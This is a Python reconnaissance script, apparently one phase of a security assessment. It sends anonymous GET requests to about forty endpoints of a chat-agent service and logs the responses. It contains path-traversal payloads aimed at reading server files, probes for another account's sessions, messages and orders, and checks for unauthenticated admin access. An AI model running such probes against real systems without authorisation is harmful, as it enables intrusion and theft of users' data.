# -*- coding: utf-8 -*-
"""Phase8: anonymous GET sweep of yet-untested surfaces on bbr (read-only, 1.4s spacing)."""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

CASES = [
    # cross-agent data candidates (anonymous)
    ("phrases_kftzc", "/api/phrases?agentAccount=kftzc"),
    ("phrases_plain", "/api/phrases"),
    ("cards_kftzc", "/api/chat/cards?agentAccount=kftzc"),
    ("pinned_kftzc", "/api/chat/pinned?agentAccount=kftzc"),
    ("sessions_kftzc", "/api/chat/sessions?agentAccount=kftzc"),
    ("blocked_sessions_kftzc", "/api/chat/blocked-sessions?agentAccount=kftzc"),
    ("agent_status_kftzc", "/api/chat/agent-status?agentAccount=kftzc"),
    ("image_stats_kftzc_anon", "/api/chat/image-stats?agentAccount=kftzc"),
    # kakou-card (PII collection card)
    ("kakou_check_fake", "/api/kakou-card/check/kakou_wbprobe_none"),
    ("kakou_latest_fake", "/api/kakou-card/latest/kakou_wbprobe_none"),
    # session data cross-access
    ("session_kftzc_anon", "/api/chat/session/pz2026_wbxskft_kftzc"),
    ("messages_kftzc_agent_view", "/api/chat/messages?sessionId=pz2026_wbxskft_kftzc&viewerType=agent"),
    ("poll_kftzc_anon", "/api/chat/poll?sessionId=pz2026_wbxskft_kftzc&lastId=0"),
    # path traversal / file read candidates
    ("files_trav1", "/api/files/..%2f..%2fpackage.json"),
    ("files_trav2", "/api/files/%2e%2e%2f%2e%2e%2fpackage.json"),
    ("files_trav3", "/api/files/....//....//package.json"),
    ("image_trav1", "/api/chat/image/..%2f..%2fpackage.json"),
    ("uploads_trav", "/uploads/..%2f..%2fpackage.json"),
    # meeting / turn / misc public
    ("turn_credentials", "/api/meeting/turn-credentials"),
    ("meeting_app_status_1", "/api/meeting-app/status/1"),
    ("meeting_app_download_1", "/api/meeting-app/download/1"),
    ("blocked_redirect_anon", "/api/auth/blocked-redirect"),
    ("payment_list_anon", "/api/payment/list"),
    ("landing_check", "/api/landing/check?domain=evil.example"),
    ("landing_any", "/api/landing/kakou_wbprobe"),
    ("domain_resolve_evil", "/api/domain/resolve?host=evil.example"),
    ("domain_resolve_kftzc", "/api/domain/resolve?host=kftzc"),
    # admin-ish endpoints (verify auth gate)
    ("admin_users", "/api/admin/users"),
    ("admin_domains", "/api/admin/domains"),
    ("admin_api_links", "/api/admin/api-links"),
    ("admin_test_oss", "/api/admin/test-oss"),
    ("custom_antired_admin_all", "/api/custom-anti-red/admin/all"),
    ("custom_antired_list", "/api/custom-anti-red/list"),
    ("channel_admin_all", "/api/channel/admin/all"),
    ("channel_list", "/api/channel/list"),
    ("cardkey_list", "/api/cardkey/list"),
    ("registerkey_list", "/api/registerkey/list"),
    ("recharge_admin_list", "/api/recharge/admin/list"),
    ("order_list_kftzc", "/api/order/list?agentAccount=kftzc"),
    ("pagecfg_override_kftzc", "/api/chat-page-config/customer-override/public?agentAccount=kftzc"),
    ("roomproduct_public_kftzc", "/api/chat-room-product/public?agentAccount=kftzc"),
    ("pagecfg_public_kftzc", "/api/chat-page-config/public?agentAccount=kftzc"),
]

out = []
for i, (name, path) in enumerate(CASES):
    r = c.send("GET", path)
    st = r.get("status")
    raw = r.get("body") or b""
    ct = (r.get("headers") or {}).get("Content-Type", "")
    rec = {"name": name, "path": path, "status": st, "ms": r.get("ms"),
           "ct": ct, "len": len(raw)}
    if "json" in ct or raw[:1] in (b"{", b"["):
        j = c.jbody(r, limit=4000)
        rec["body"] = j
    else:
        rec["body_head"] = raw[:120].decode("utf-8", "replace")
    out.append(rec)
    print(f"{i:02d} {name:26s} {st} len={len(raw):5d} {json.dumps(rec.get('body', rec.get('body_head')), ensure_ascii=False)[:150]}", flush=True)
    time.sleep(1.4)

open("p8_anon_sweep.json", "w", encoding="utf-8").write(json.dumps(out, ensure_ascii=False, indent=1))
print("saved", len(out))
